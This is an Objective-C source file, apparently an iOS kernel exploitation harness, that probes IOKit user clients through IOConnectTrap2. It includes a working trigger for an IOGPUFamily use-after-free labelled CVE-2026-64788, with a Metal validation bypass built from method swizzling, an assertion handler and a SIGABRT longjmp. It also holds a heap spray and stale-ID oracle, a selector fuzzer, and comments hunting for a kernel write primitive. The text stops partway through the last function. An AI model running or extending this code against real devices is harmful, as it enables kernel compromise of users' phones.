        // and trap2 with real arguments, in case 0,0 is what gets refused
        const uint64_t args[] = {0, 1, 0x1000, 0xffff, 0x10000,
                                 0x4141414141414141ULL, 0xffffffffffffffffULL};
        for (int ai = 0; ai < 7; ai++) {
            kern_return_t kr = trap2(c, 3, args[ai], args[ai]);
            if (kr != 0xe00002c2 && kr != 0xe00002c0 && kr != 0xe00002bd)
                [out appendFormat:@"  trap2 sel=3 arg=%#llx -> kr=%#x\n",
                    (unsigned long long)args[ai], kr];
        }
        IOServiceClose(c);
    }
    [out appendString:@"trap probe done\n"];
    return out;
}

// ---- IOCoreSurfaceRoot via IOConnectTrap2 ----------------------------------
// The trap probe found the one client where IOConnectTrap2 actually
// discriminates: IOCoreSurfaceRoot answers sel=6 and sel=7 with 0xe00002bf and
// everything else with kr=0, while AppleJPEGDriver, AppleKeyStore,
// AppleM2ScalerCSCDriver, ANEDriverRoot and AppleCLCD2 answer kr=0 for all 64
// selectors (which looks like the trap path being ignored rather than worked).
//
// IOCoreSurfaceRoot is the IOSurface service - the family with a known UAF
// (CVE-2026-64788) - and IOConnectTrap2 hands the driver two raw 64-bit scalars
// with no struct marshalling at all, so a selector that reads them gets a fully
// controlled value.  This sweeps selectors 0..255 with several argument pairs
// and reports every code that is neither kr=0 nor the 0xe00002bf we already
// know about.
NSString *ModSurfaceTrap(void) {
    NSMutableString *out = [NSMutableString string];
    IOConnectTrap2_fn trap2 = (IOConnectTrap2_fn)dlsym(RTLD_DEFAULT,
                                                       "IOConnectTrap2");
    if (!trap2) { [out appendString:@"IOConnectTrap2 not resolvable\n"]; return out; }

    io_connect_t c = 0;
    int r = openUserClient("IOCoreSurfaceRoot", 0, &c);
    if (r != 0) { [out appendFormat:@"IOCoreSurfaceRoot: not openable (kr=%#x)\n", r]; return out; }
    [out appendString:@"IOCoreSurfaceRoot type=0: OPEN - trap2 argument hunt\n"];

    struct { uint64_t a, b; const char *lbl; } args[] = {
        {0, 0, "0,0"}, {1, 0, "1,0"}, {0, 1, "0,1"}, {1, 1, "1,1"},
        {0xffffffffffffffffULL, 0, "-1,0"},
        {0x4141414141414141ULL, 0x4242424242424242ULL, "A,B"},
        {0x1000, 0x1000, "0x1000,0x1000"},
        {0x10000, 0, "0x10000,0"},
        {0x7fffffff, 0, "0x7fffffff,0"},
    };
    const int na = 9;

    int interesting = 0;
    for (uint32_t sel = 0; sel < 256; sel++) {
        for (int ai = 0; ai < na; ai++) {
            kern_return_t kr = trap2(c, sel, args[ai].a, args[ai].b);
            if (kr == KERN_SUCCESS || kr == 0xe00002bf) continue;
            interesting++;
            [out appendFormat:@"  sel=%3u args=%-18s kr=%#x\n",
                sel, args[ai].lbl, kr];
            if (interesting > 200) { IOServiceClose(c); return out; }
        }
    }
    [out appendFormat:@"interesting (not kr=0, not 0xe00002bf): %d\n", interesting];

    // and sel=6/7, which answered 0xe00002bf, with a range of arguments to see
    // whether any value gets past it
    [out appendString:@"sel 6/7 argument range:\n"];
    const uint64_t vals[] = {0, 1, 2, 4, 8, 0x10, 0x20, 0x40, 0x80, 0x100,
                             0x1000, 0x10000, 0x100000, 0x1000000,
                             0x100000000ULL, 0xffffffffffffffffULL};
    for (int si = 0; si < 2; si++) {
        uint32_t sel = (si == 0) ? 6 : 7;
        for (int vi = 0; vi < 16; vi++) {
            kern_return_t kr = trap2(c, sel, vals[vi], vals[vi]);
            if (kr != 0xe00002bf)
                [out appendFormat:@"  sel=%u arg=%#llx -> kr=%#x\n",
                    sel, (unsigned long long)vals[vi], kr];
        }
    }
    IOServiceClose(c);
    [out appendString:@"surface trap done\n"];
    return out;
}

// ---- CVE-2026-64788: IOGPUFamily UAF, on the exact hardware it was tested on
//
// This is the one lead that is documented as working on iPhone 12 / A14, which
// is this device (iPhone13,1, iOS 26.2 - affected, fixed in 26.6.1).
//
// Root cause: IOGPUDevice::create_resource_iosurface allocates an IOGPUSysMemory
// (~0x100 bytes, kalloc.256), registers it in the device's resource table, then
// runs a dimension overflow check (ADDS width+height).  The overflow branch
// returns kIOReturnInvalid WITHOUT releasing the object, leaving a stale live
// entry in the resource table pointing at freed memory.
//
// Dereference: IOGPUDevice::set_resource_purgeable -> get_resource_by_id() finds
// the dangling entry and accesses it non-vtably:
//   +0x24  ldaddl  atomic decrement; old value decides the next step
//   +0x28  ldr x1  -> IOGPUMemory::setAllocation      (only if old != 0)
//   +0x10  ldr x0  -> IOCommandGate arg               (skipped if 0)
//
// Trigger: Metal's -[MTLDevice newTextureWithDescriptor:iosurface:plane:] with a
// 1x65535 IOSurface packs (height<<16)|width so ADDS overflows in the kernel.
//
// Detection oracle: set_resource_purgeable(id) via IOConnectTrap2(conn,3,id,0)
// returns 0xe00002c2 for a nonexistent ID; after the UAF + spray the stale ID
// returns 0xe0002be.
//
// The public PoC uses DYLD_INTERPOSE to bypass Metal's client-side validation.
// That is DEAD on this build - measured: our own IOConnectCallMethod while the
// hook was armed was seen zero times by the hook.  So the bypass is rebuilt from
// pieces that do work here:
//   * swizzle MTLTextureDescriptorInternal validateWithDevice: (ObjC runtime)
//   * install a no-op NSAssertionHandler on the thread
//   * install a SIGABRT handler that siglongjmps out of abort(), which covers
//     _mtlValidateStrideTextureParameters and every other abort() in the path
//     without touching any const page.
//
// SAFETY: expected to panic.  Everything is logged to Documents/jpeguaf.log.

// Collect EVERY mach send right whose trap2(sel=3, id=1) is not 0xe00002c2,
// together with what id=2 answers.  Guessing a signature has now failed twice:
//   run 1 accepted any port not in three excluded codes, and picked one where
//          set_resource_purgeable returns kr=0 for EVERY id (baseline 128/128)
//   run 2 required id=1 kr=0 AND id=2 0xe00002c2, and found nothing at all
// so the honest approach is to enumerate the candidates with their codes and
// try the UAF on each of them.
static NSArray *gpu_candidate_conns(void) {
    NSMutableArray *cands = [NSMutableArray array];
    IOConnectTrap2_fn t2 = (IOConnectTrap2_fn)dlsym(RTLD_DEFAULT,
                                                    "IOConnectTrap2");
    if (!t2) return cands;
    mach_port_name_array_t names = NULL;
    mach_port_type_array_t types = NULL;
    mach_msg_type_number_t ncnt = 0, tcnt = 0;
    if (mach_port_names(mach_task_self(), &names, &ncnt, &types, &tcnt)
        != KERN_SUCCESS) return cands;
    for (mach_msg_type_number_t i = 0; i < ncnt; i++) {
        if (!(types[i] & MACH_PORT_TYPE_SEND)) continue;
        mach_port_name_t p = names[i];
        if (p < 0x100 || p > 0xFFFF) continue;
        kern_return_t k1 = t2((io_connect_t)p, 3, 1, 0);
        if (k1 == (kern_return_t)0xe00002c2) continue;
        kern_return_t k2 = t2((io_connect_t)p, 3, 2, 0);
        kern_return_t k5 = t2((io_connect_t)p, 3, 5, 0);
        [cands addObject:@{ @"port": @(p),
                            @"k1": @(k1), @"k2": @(k2), @"k5": @(k5) }];
        jpegUAFFlog([NSString stringWithFormat:
                    @"[candidate] port=0x%x id1=%#x id2=%#x id5=%#x",
                    p, k1, k2, k5]);
    }
    vm_deallocate(mach_task_self(), (vm_address_t)names,
                  ncnt * sizeof(mach_port_name_t));
    vm_deallocate(mach_task_self(), (vm_address_t)types,
                  tcnt * sizeof(mach_port_type_t));
    return cands;
}

// SIGABRT escape: abort() in Metal's validation path is a noreturn call, so the
// only way past it without interposing is to longjmp out of the signal handler.
static sigjmp_buf gpu_abort_jmp;
static volatile int gpu_abort_armed = 0;

static void gpu_abort_handler(int sig) {
    (void)sig;
    if (!gpu_abort_armed) return;
    gpu_abort_armed = 0;
    siglongjmp(gpu_abort_jmp, 1);
}

@interface _GpuAssertHandler : NSAssertionHandler @end
@implementation _GpuAssertHandler
- (void)handleFailureInMethod:(SEL)sel object:(id)obj
                         file:(NSString *)f lineNumber:(NSInteger)l
                  description:(NSString *)fmt, ... { }
- (void)handleFailureInFunction:(NSString *)fn
                           file:(NSString *)f lineNumber:(NSInteger)l
                    description:(NSString *)fmt, ... { }
@end

static void gpu_bypass_validation(void) {
    Class cls = objc_getClass("MTLTextureDescriptorInternal");
    if (!cls) cls = objc_getClass("_MTLTextureDescriptorInternal");
    if (cls) {
        SEL s = NSSelectorFromString(@"validateWithDevice:");
        Method m = class_getInstanceMethod(cls, s);
        if (!m) { s = NSSelectorFromString(@"validate");
                  m = class_getInstanceMethod(cls, s); }
        if (m) {
            method_setImplementation(m, imp_implementationWithBlock(
                ^(__unused id _s, __unused id _d) { }));
            jpegUAFFlog(@"[+] descriptor validator no-op installed");
        }
    }
    [[NSThread currentThread] threadDictionary][NSAssertionHandlerKey]
        = [[_GpuAssertHandler alloc] init];
    struct sigaction sa;
    memset(&sa, 0, sizeof sa);
    sa.sa_handler = gpu_abort_handler;
    sigemptyset(&sa.sa_mask);
    sa.sa_flags = 0;
    sigaction(SIGABRT, &sa, NULL);
    jpegUAFFlog(@"[+] validation bypass: swizzle + assertion handler + SIGABRT");
}

static io_connect_t gpu_open_agx(uint32_t *outType);

NSString *ModGPUUAF(void) {
    NSMutableString *out = [NSMutableString string];
    [@"" writeToFile:jpegUAFFile() atomically:YES
             encoding:NSUTF8StringEncoding error:nil];

    IOConnectTrap2_fn t2 = (IOConnectTrap2_fn)dlsym(RTLD_DEFAULT,
                                                    "IOConnectTrap2");
    if (!t2) { [out appendString:@"IOConnectTrap2 not resolvable\n"]; return out; }
    [out appendString:@"IOConnectTrap2 resolved\n"];

    id<MTLDevice> dev = MTLCreateSystemDefaultDevice();
    if (!dev) { [out appendString:@"no Metal device\n"]; return out; }
    jpegUAFFlog([NSString stringWithFormat:@"[+] Metal device: %s",
                 dev.name.UTF8String]);
    [out appendFormat:@"Metal device: %s\n", dev.name.UTF8String];

    gpu_bypass_validation();

    NSArray *cands = gpu_candidate_conns();
    jpegUAFFlog([NSString stringWithFormat:@"[+] %u candidate connection(s)",
                 (unsigned)cands.count]);
    [out appendFormat:@"%u candidate connection(s)\n", (unsigned)cands.count];
    if (!cands.count) {
        [out appendString:@"no candidate connection\n"];
        return out;
    }

    // The real GPU resource user client: AGXAccelerator* opened via the plane
    // walk.  Its baseline is the documented one (every ID -> 0xe00002c2).
    uint32_t agxType = 0;
    io_connect_t agx = gpu_open_agx(&agxType);
    if (agx) {
        jpegUAFFlog([NSString stringWithFormat:
                    @"[+] AGX user client conn=0x%x type=%u", agx, agxType]);
        [out appendFormat:@"AGX user client conn=0x%x type=%u\n", agx, agxType];
    } else {
        [out appendString:@"AGX user client not openable\n"];
    }

    for (NSDictionary *cd in cands) {
    io_connect_t conn = (io_connect_t)[cd[@"port"] unsignedIntValue];
    if (agx) conn = agx;   // prefer the connection with the real baseline
    jpegUAFFlog([NSString stringWithFormat:@"[+] trying conn=0x%x", conn]);
    [out appendFormat:@"conn=0x%x: id1=%#x id2=%#x id5=%#x\n", conn,
        [cd[@"k1"] unsignedIntValue], [cd[@"k2"] unsignedIntValue],
        [cd[@"k5"] unsignedIntValue]];

    // baseline: how many of IDs 1..128 do NOT answer 0xe00002c2?
    int baselineOdd = 0;
    for (uint32_t id = 1; id <= 128; id++) {
        kern_return_t kr = t2(conn, 3, id, 0);
        if (kr != (kern_return_t)0xe00002c2) {
            baselineOdd++;
            jpegUAFFlog([NSString stringWithFormat:
                        @"[baseline] id=%u kr=%#x", id, kr]);
        }
    }
    jpegUAFFlog([NSString stringWithFormat:@"[baseline] odd=%d of 128",
                 baselineOdd]);
    [out appendFormat:@"  baseline: %d of 128 IDs not 0xe00002c2\n", baselineOdd];
    if (baselineOdd > 8) {
        // This connection answers set_resource_purgeable for almost every ID,
        // which is not the documented GPU resource behaviour.  The PoC's oracle
        // needs a connection where exactly one ID differs.
        jpegUAFFlog(@"  skipping: baseline not discriminating");
        [out appendString:@"  skipping - baseline not discriminating\n"];
        continue;
    }

    // plant the UAF: 1 x 65535 IOSurface + overflow texture descriptor.
    // The baseline is now exactly the documented one (0 of 128), so the oracle
    // is on the right connection - what is missing is the trigger.  The result
    // of every attempt is printed, and several dimension shapes are tried,
    // because the overflow that reaches the kernel's ADDS check depends on how
    // (height<<16)|width packs.
    uint32_t stale = 0;
    struct { uint32_t w, h; const char *lbl; } shapes[] = {
        {1, 0xFFFF, "1 x 65535"},
        {0xFFFF, 1, "65535 x 1"},
        {0xFFFF, 0xFFFF, "65535 x 65535"},
        {0x10000, 1, "65536 x 1"},
        {1, 0x10000, "1 x 65536"},
    };
    for (int si = 0; si < 5 && !stale; si++) {
        NSDictionary *props = @{
            (id)kIOSurfaceWidth:           @(shapes[si].w),
            (id)kIOSurfaceHeight:          @(shapes[si].h),
            (id)kIOSurfaceBytesPerElement: @(4),
            (id)kIOSurfacePixelFormat:     @(0x42475241),
        };
        IOSurfaceRef surf = IOSurfaceCreate((__bridge CFDictionaryRef)props);
        if (!surf) {
            [out appendFormat:@"  %s: IOSurfaceCreate failed\n", shapes[si].lbl];
            continue;
        }
        [out appendFormat:@"  %s: surface %lux%lu\n", shapes[si].lbl,
            (unsigned long)IOSurfaceGetWidth(surf),
            (unsigned long)IOSurfaceGetHeight(surf)];

        MTLTextureDescriptor *desc = [MTLTextureDescriptor new];
        desc.textureType      = MTLTextureType2D;
        desc.pixelFormat      = MTLPixelFormatBGRA8Unorm;
        desc.width            = shapes[si].w;
        desc.height           = shapes[si].h;
        desc.mipmapLevelCount = 1;
        desc.usage            = MTLTextureUsageShaderRead;

        gpu_abort_armed = 1;
        if (sigsetjmp(gpu_abort_jmp, 1) == 0) {
            id<MTLTexture> tex = [dev newTextureWithDescriptor:desc
                                                     iosurface:surf plane:0];
            [out appendFormat:@"  %s: newTexture -> %s\n", shapes[si].lbl,
                tex ? "OK" : "nil"];
            jpegUAFFlog([NSString stringWithFormat:@"[uaf] %s -> %@",
                         shapes[si].lbl, tex]);
        } else {
            [out appendFormat:@"  %s: escaped abort()\n", shapes[si].lbl];
            jpegUAFFlog([NSString stringWithFormat:@"[uaf] %s escaped abort",
                         shapes[si].lbl]);
        }
        gpu_abort_armed = 0;
        CFRelease(surf);

        // scan for the stale ID.  The public PoC scans 1..128, but resource IDs are
        // not guaranteed to start low on every build, so the range is widened and
        // every non-baseline answer is reported rather than only the first.
        for (uint32_t id = 1; id <= 4096; id++) {
            kern_return_t kr = t2(conn, 3, id, 0);
            if (kr != (kern_return_t)0xe00002c2) {
                jpegUAFFlog([NSString stringWithFormat:
                            @"[uaf] id=%u kr=%#x", id, kr]);
                [out appendFormat:@"  id %u -> kr=%#x\n", id, kr];
                if (!stale) stale = id;
            }
        }
        [out appendFormat:@"  scan 1..4096 done\n"];
    }

    // scan for the stale ID
    for (uint32_t id = 1; id <= 128; id++) {
        kern_return_t kr = t2(conn, 3, id, 0);
        if (kr != (kern_return_t)0xe00002c2) {
            jpegUAFFlog([NSString stringWithFormat:
                        @"[uaf] stale_id=%u kr=%#x", id, kr]);
            stale = id;
            break;
        }
    }
    if (!stale) {
        [out appendString:@"no stale ID - create_resource_iosurface did not fire\n"];
        jpegUAFFlog(@"[!] no stale ID");
        continue;
    }
    [out appendFormat:@"STALE ID = %u\n", stale];

    // spray kalloc.256 so the freed IOGPUSysMemory slot is ours
    NSMutableArray *spray = [NSMutableArray arrayWithCapacity:0x300];
    for (int i = 0; i < 0x300; i++) {
        id<MTLBuffer> b = [dev newBufferWithLength:0x100
                                          options:MTLResourceStorageModeShared];
        if (!b) break;
        memset(b.contents, 0, 0x100);   // zero +0x10/+0x24/+0x28 = safe path
        [spray addObject:b];
    }
    jpegUAFFlog([NSString stringWithFormat:@"[+] sprayed %u x 0x100",
                 (unsigned)spray.count]);
    [out appendFormat:@"sprayed %u x 0x100-byte buffers\n", (unsigned)spray.count];

    // confirm
    kern_return_t ckr = t2(conn, 3, stale, 0);
    jpegUAFFlog([NSString stringWithFormat:
                @"[confirm] set_resource_purgeable(%u) -> kr=%#x", stale, ckr]);
    [out appendFormat:@"confirm: set_resource_purgeable(%u) -> kr=%#x\n",
        stale, ckr];
    if (ckr == (kern_return_t)0xe0002be) {
        [out appendString:@"*** UAF CONFIRMED: stale entry processed ***\n"];
        jpegUAFFlog(@"*** UAF CONFIRMED ***");
        break;
    }
    }   // next candidate connection
    [out appendFormat:@"log: %@\n", jpegUAFFile()];
    return out;
}

// ---- find the REAL GPU resource connection --------------------------------
// The first GPU UAF run found "resource conn=0x5a03" but that is almost
// certainly wrong: the port scan accepts the first port whose
// trap2(p,3,1,0) is not one of three excluded codes, and on this build trap2
// returns kr=0 for nearly everything, so it just picked an arbitrary port.
// The proof is in the baseline - the PoC expects every ID 1..128 to answer
// 0xe00002c2, and instead all 128 answered something else, and
// set_resource_purgeable(1) returned kr=0.
//
// So this measures the actual distribution: for every send right in the task,
// what does trap2(p,3,1,0) return?  If one port answers 0xe00002c2 and the rest
// answer kr=0, that port is the resource connection and the PoC's oracle works
// after all.  It also probes the AGXAcceleratorG15P_B0 user clients we can open
// directly, at every type, which is a connection we know is real.
NSString *ModGPUConnFind(void) {
    NSMutableString *out = [NSMutableString string];
    IOConnectTrap2_fn t2 = (IOConnectTrap2_fn)dlsym(RTLD_DEFAULT,
                                                    "IOConnectTrap2");
    if (!t2) { [out appendString:@"IOConnectTrap2 not resolvable\n"]; return out; }

    [out appendString:@"mach send-rights in this task, trap2(p,3,1,0):\n"];
    mach_port_name_array_t names = NULL;
    mach_port_type_array_t types = NULL;
    mach_msg_type_number_t ncnt = 0, tcnt = 0;
    if (mach_port_names(mach_task_self(), &names, &ncnt, &types, &tcnt)
        != KERN_SUCCESS) {
        [out appendString:@"mach_port_names failed\n"]; return out;
    }
    NSMutableDictionary *dist = [NSMutableDictionary dictionary];
    int sends = 0;
    for (mach_msg_type_number_t i = 0; i < ncnt; i++) {
        if (!(types[i] & MACH_PORT_TYPE_SEND)) continue;
        if (names[i] < 0x100 || names[i] > 0xFFFF) continue;
        sends++;
        kern_return_t kr = t2((io_connect_t)names[i], 3, 1, 0);
        NSString *k = [NSString stringWithFormat:@"%#x", kr];
        NSNumber *n = dist[k];
        dist[k] = @(n ? n.unsignedIntValue + 1 : 1);
    }
    [out appendFormat:@"  send rights in 0x100..0xFFFF: %d\n", sends];
    for (NSString *k in dist)
        [out appendFormat:@"    trap2 sel=3 -> %@ : %@ ports\n", k, dist[k]];
    vm_deallocate(mach_task_self(), (vm_address_t)names,
                  ncnt * sizeof(mach_port_name_t));
    vm_deallocate(mach_task_self(), (vm_address_t)types,
                  tcnt * sizeof(mach_port_type_t));

    // the AGX user clients we can open ourselves
    for (uint32_t type = 0; type < 4; type++) {
        io_connect_t c = 0;
        int r = openUserClient("AGXAcceleratorG15P_B0", type, &c);
        if (r != 0) continue;
        [out appendFormat:@"AGXAcceleratorG15P_B0 type=%u: OPEN\n", type];
        NSMutableDictionary *d2 = [NSMutableDictionary dictionary];
        for (uint32_t id = 1; id <= 32; id++) {
            kern_return_t kr = t2(c, 3, id, 0);
            NSString *k = [NSString stringWithFormat:@"%#x", kr];
            NSNumber *n = d2[k];
            d2[k] = @(n ? n.unsignedIntValue + 1 : 1);
        }
        for (NSString *k in d2)
            [out appendFormat:@"    sel=3 id 1..32 -> %@ : %@\n", k, d2[k]];
        IOServiceClose(c);
    }
    [out appendString:@"conn find done\n"];
    return out;
}

// ---- the GPU resource connection is OUR OWN AGX user client ----------------
// The mach-port scan finds exactly one port whose trap2(sel=3,id=1) is not
// 0xe00002c2, but that port answers kr=0 for EVERY id (id1=0 id2=0 id5=0,
// baseline 128 of 128), so it is a port where trap2 sel=3 is a no-op, not the
// GPU resource connection.
//
// The resource connection must be a user client WE open to the GPU device.
// The plane enumeration proved AGXAcceleratorG15P_B0 opens at type 1, so this
// opens it by walking the IOService plane (not by name, which is what
// openUserClient does and what may be failing here) and probes trap2 sel=3
// across every type.
NSString *ModAGXTrap(void) {
    NSMutableString *out = [NSMutableString string];
    IOConnectTrap2_fn t2 = (IOConnectTrap2_fn)dlsym(RTLD_DEFAULT,
                                                    "IOConnectTrap2");
    if (!t2) { [out appendString:@"IOConnectTrap2 not resolvable\n"]; return out; }

    // walk the plane to find every service named AGXAccelerator*
    io_iterator_t it = 0;
    CFMutableDictionaryRef m = IOServiceMatching(kIOServicePlane);
    kern_return_t gk = IOServiceGetMatchingServices(kIOMainPortDefault, m, &it);
    if (gk != KERN_SUCCESS || !it) {
        [out appendFormat:@"plane walk failed kr=%#x\n", gk];
        return out;
    }
    io_service_t svc;
    int opened = 0;
    while ((svc = IOIteratorNext(it)) != 0) {
        io_name_t nm;
        if (IORegistryEntryGetName(svc, nm) != KERN_SUCCESS) { IOObjectRelease(svc); continue; }
        if (strncmp(nm, "AGXAccelerator", 13) != 0) { IOObjectRelease(svc); continue; }
        for (uint32_t type = 0; type < 8; type++) {
            io_connect_t c = 0;
            kern_return_t okr = IOServiceOpen(svc, mach_task_self(), type, &c);
            if (okr != KERN_SUCCESS || !c) continue;
            opened++;
            [out appendFormat:@"%s type=%u: OPEN\n", nm, type];
            NSMutableDictionary *d = [NSMutableDictionary dictionary];
            for (uint32_t id = 1; id <= 32; id++) {
                kern_return_t kr = t2(c, 3, id, 0);
                NSString *k = [NSString stringWithFormat:@"%#x", kr];
                NSNumber *n = d[k];
                d[k] = @(n ? n.unsignedIntValue + 1 : 1);
            }
            for (NSString *k in d)
                [out appendFormat:@"    sel=3 id 1..32 -> %@ : %@\n", k, d[k]];
            // and the full selector range, in case sel=3 is not the right one
            int live = 0;
            for (uint32_t sel = 0; sel < 64; sel++) {
                kern_return_t kr = t2(c, sel, 1, 0);
                if (kr == KERN_SUCCESS) live++;
            }
            [out appendFormat:@"    trap2 sweep 0..63 -> kr=0 on %d\n", live];
            IOServiceClose(c);
        }
        IOObjectRelease(svc);
    }
    IOObjectRelease(it);
    [out appendFormat:@"AGX user clients opened: %d\n", opened];
    [out appendString:@"agx trap done\n"];
    return out;
}

// ---- open the REAL GPU resource user client -------------------------------
// The AGX trap probe found it.  Two things were wrong before:
//   1. the service is AGXAcceleratorG13P_B0 on this A14 device - G15P is the
//      A17 Pro name and belongs to the OTHER phone, so every earlier AGX probe
//      on the 12 mini was driving a service that does not exist here;
//   2. the mach-port scan finds one port whose trap2(sel=3,id=1) is not
//      0xe00002c2, but that port answers kr=0 for every id, so it is a no-op.
// The user client we open ourselves gives exactly the documented baseline:
//      sel=3 id 1..32 -> 0xe00002c2 : 32
// which is the oracle CVE-2026-64788 is built on.  This opens it by walking the
// IOService plane and matching the AGXAccelerator prefix, at every type.
static io_connect_t gpu_open_agx(uint32_t *outType) {
    io_iterator_t it = 0;
    CFMutableDictionaryRef m = IOServiceMatching(kIOServicePlane);
    if (IOServiceGetMatchingServices(kIOMainPortDefault, m, &it) != KERN_SUCCESS
        || !it) return 0;
    io_connect_t found = 0;
    io_service_t svc;
    while ((svc = IOIteratorNext(it)) != 0) {
        io_name_t nm;
        if (IORegistryEntryGetName(svc, nm) == KERN_SUCCESS &&
            strncmp(nm, "AGXAccelerator", 13) == 0) {
            for (uint32_t type = 0; type < 8 && !found; type++) {
                io_connect_t c = 0;
                if (IOServiceOpen(svc, mach_task_self(), type, &c) == KERN_SUCCESS
                    && c) {
                    found = c;
                    if (outType) *outType = type;
                }
            }
        }
        IOObjectRelease(svc);
        if (found) break;
    }
    IOObjectRelease(it);
    return found;
}

// ---- systematic selector fuzzing over every openable user client -----------
// All five public bugs on this version are now driven to measured ends.  The
// next step is to stop chasing other people's PoCs and fuzz the surface we can
// actually reach, now that it is mapped correctly:
//   * the plane walk (not IOServiceNameMatching) is what finds the services -
//     it found 66 openable of 1210, including AGXAcceleratorG13P_B0 which the
//     name-based lookup missed entirely;
//   * IOConnectTrap2 hands the driver two raw 64-bit scalars with no
//     marshalling, which is the shortest path to a driver that trusts them.
//
// This walks the plane, opens every service at types 0..3, and for each
// connection sweeps selectors with controlled arguments through BOTH entry
// points, reporting every return code that is not one of the four boring ones
// (kr=0, 0xe00002c2 bad argument, 0xe00002c0 not open, 0xe00002bd no memory).
// A code that changes when the argument changes is a field the driver read;
// a fault is a bug.
//
// SAFETY: arguments are deliberately NOT wild kernel pointers - only small
// integers, length-like values and repeated marker patterns.  Everything is
// logged to Documents/jpeguaf.log as it happens, because a panic kills the
// streamed stdout but not the file.

static void fuzzLog(NSString *s) { jpegUAFFlog(s); }

NSString *ModSelectorFuzz(void) {
    NSMutableString *out = [NSMutableString string];
    [@"" writeToFile:jpegUAFFile() atomically:YES
             encoding:NSUTF8StringEncoding error:nil];

    IOConnectTrap2_fn t2 = (IOConnectTrap2_fn)dlsym(RTLD_DEFAULT,
                                                    "IOConnectTrap2");
    if (!t2) { [out appendString:@"IOConnectTrap2 not resolvable\n"]; return out; }

    // controlled argument values: small ints, length-like, markers.
    // No wild pointers - a fuzz run that panics teaches nothing.
    const uint64_t args[] = {
        0, 1, 2, 3, 4, 7, 8, 0x10, 0x20, 0x40, 0x80, 0xff, 0x100, 0x1000,
        0x10000, 0x100000, 0x1000000, 0x7fffffff, 0x80000000,
        0xffffffffffffffffULL, 0x4141414141414141ULL, 0xdeadbeefcafe1234ULL,
    };
    const int nargs = 21;

    io_iterator_t it = 0;
    CFMutableDictionaryRef m = IOServiceMatching(kIOServicePlane);
    if (IOServiceGetMatchingServices(kIOMainPortDefault, m, &it) != KERN_SUCCESS
        || !it) {
        [out appendString:@"plane walk failed\n"];
        return out;
    }

    int total = 0, opened = 0, interesting = 0;
    NSMutableDictionary *codeDist = [NSMutableDictionary dictionary];
    // up to 6 examples per code, so the interesting ones are actionable
    NSMutableDictionary *codeEx = [NSMutableDictionary dictionary];
    #define FUZZ_NOTE(kr, fmt, ...) do { \
        NSString *k = [NSString stringWithFormat:@"%#x", (kr)]; \
        NSNumber *n = codeDist[k]; \
        codeDist[k] = @(n ? n.unsignedIntValue + 1 : 1); \
        NSMutableArray *ex = codeEx[k]; \
        if (!ex) { ex = [NSMutableArray array]; codeEx[k] = ex; } \
        if (ex.count < 6) [ex addObject:[NSString stringWithFormat:fmt, ##__VA_ARGS__]]; \
    } while (0)

    io_service_t svc;
    while ((svc = IOIteratorNext(it)) != 0) {
        total++;
        io_name_t nm;
        if (IORegistryEntryGetName(svc, nm) != KERN_SUCCESS) {
            IOObjectRelease(svc); continue;
        }
        for (uint32_t type = 0; type < 4; type++) {
            io_connect_t c = 0;
            if (IOServiceOpen(svc, mach_task_self(), type, &c) != KERN_SUCCESS
                || !c) continue;
            opened++;

            // ---- trap2 sweep ----
            for (uint32_t sel = 0; sel < 64; sel++) {
                for (int ai = 0; ai < nargs; ai++) {
                    kern_return_t kr = t2(c, sel, args[ai], args[ai]);
                    if (kr == KERN_SUCCESS || kr == 0xe00002c2 ||
                        kr == 0xe00002c0 || kr == 0xe00002bd) continue;
                    interesting++;
                    FUZZ_NOTE(kr, @"trap2 %s t%u s%u a%#llx", nm, type, sel,
                              (unsigned long long)args[ai]);
                    fuzzLog([NSString stringWithFormat:
                             @"trap2 %s type=%u sel=%u arg=%#llx -> %#x",
                             nm, type, sel, (unsigned long long)args[ai], kr]);
                }
            }

            // ---- struct sweep: a marker at each of the first 16 words ----
            const size_t N = 256;
            uint8_t *buf = (uint8_t *)calloc(1, N);
            if (buf) {
                for (uint32_t sel = 0; sel < 64; sel++) {
                    for (int w = 0; w < 16; w++) {
                        memset(buf, 0, N);
                        // a distinct value in every word, so a driver that
                        // reads any one of them sees something it has not seen
                        for (size_t i = 0; i < N; i += 8)
                            *(uint64_t *)(buf + i) =
                                0xC0DE000000000000ULL + (i / 8) + 1 + w;
                        size_t outn = N;
                        kern_return_t kr = IOConnectCallStructMethod(c, sel,
                                                    buf, N, buf, &outn);
                        if (kr == KERN_SUCCESS || kr == 0xe00002c2 ||
                            kr == 0xe00002c0 || kr == 0xe00002bd) continue;
                        interesting++;
                        FUZZ_NOTE(kr, @"struct %s t%u s%u w%d out%zu", nm, type,
                                  sel, w, outn);
                        fuzzLog([NSString stringWithFormat:
                                 @"struct %s type=%u sel=%u w=%d -> %#x out=%zu",
                                 nm, type, sel, w, kr, outn]);
                    }
                }
                free(buf);
            }
            IOServiceClose(c);
        }
        IOObjectRelease(svc);
        if (total >= 4000) break;
    }
    IOObjectRelease(it);

    [out appendFormat:@"plane: %d services, %d opened\n", total, opened];
    [out appendFormat:@"interesting return codes: %d\n", interesting];
    for (NSString *k in codeDist) {
        [out appendFormat:@"  %@ : %@\n", k, codeDist[k]];
        for (NSString *e in codeEx[k]) [out appendFormat:@"      %@\n", e];
    }
    [out appendFormat:@"log: %@\n", jpegUAFFile()];
    return out;
}

// ---- drill AGXAcceleratorG13P_B0 type=1 selector 4 -------------------------
// The fuzzer found the one argument-dependent selector on the whole surface:
// IOConnectTrap2(AGXAcceleratorG13P_B0, type=1, sel=4, arg) returns kr=0xe for
// args 2,3,4,7,8,0x10 and one of the boring codes for the rest - i.e. the
// driver READS the argument we hand it, which nothing else on the surface does.
// 0xe is not a standard IOKit code, so it is a driver-specific status.
//
// IOConnectTrap2 gives two raw 64-bit scalars with no marshalling, so if this
// selector turns out to take an offset, a length or an index, it is the shortest
// path to a kernel write we have found.  This maps arg -> code across the whole
// range, for selector 4 and its neighbours, and also with the second argument
// held at a fixed value to see whether the two arguments are independent.
NSString *ModAGXSel4(void) {
    NSMutableString *out = [NSMutableString string];
    IOConnectTrap2_fn t2 = (IOConnectTrap2_fn)dlsym(RTLD_DEFAULT,
                                                    "IOConnectTrap2");
    if (!t2) { [out appendString:@"IOConnectTrap2 not resolvable\n"]; return out; }

    uint32_t type = 0;
    io_connect_t c = gpu_open_agx(&type);
    if (!c) { [out appendString:@"AGX user client not openable\n"]; return out; }
    [out appendFormat:@"AGXAccelerator conn=0x%x type=%u\n", c, type];

    // 1. full argument sweep on selector 4, second argument fixed at 0
    [out appendString:@"sel=4, arg0 sweep (arg1=0):\n"];
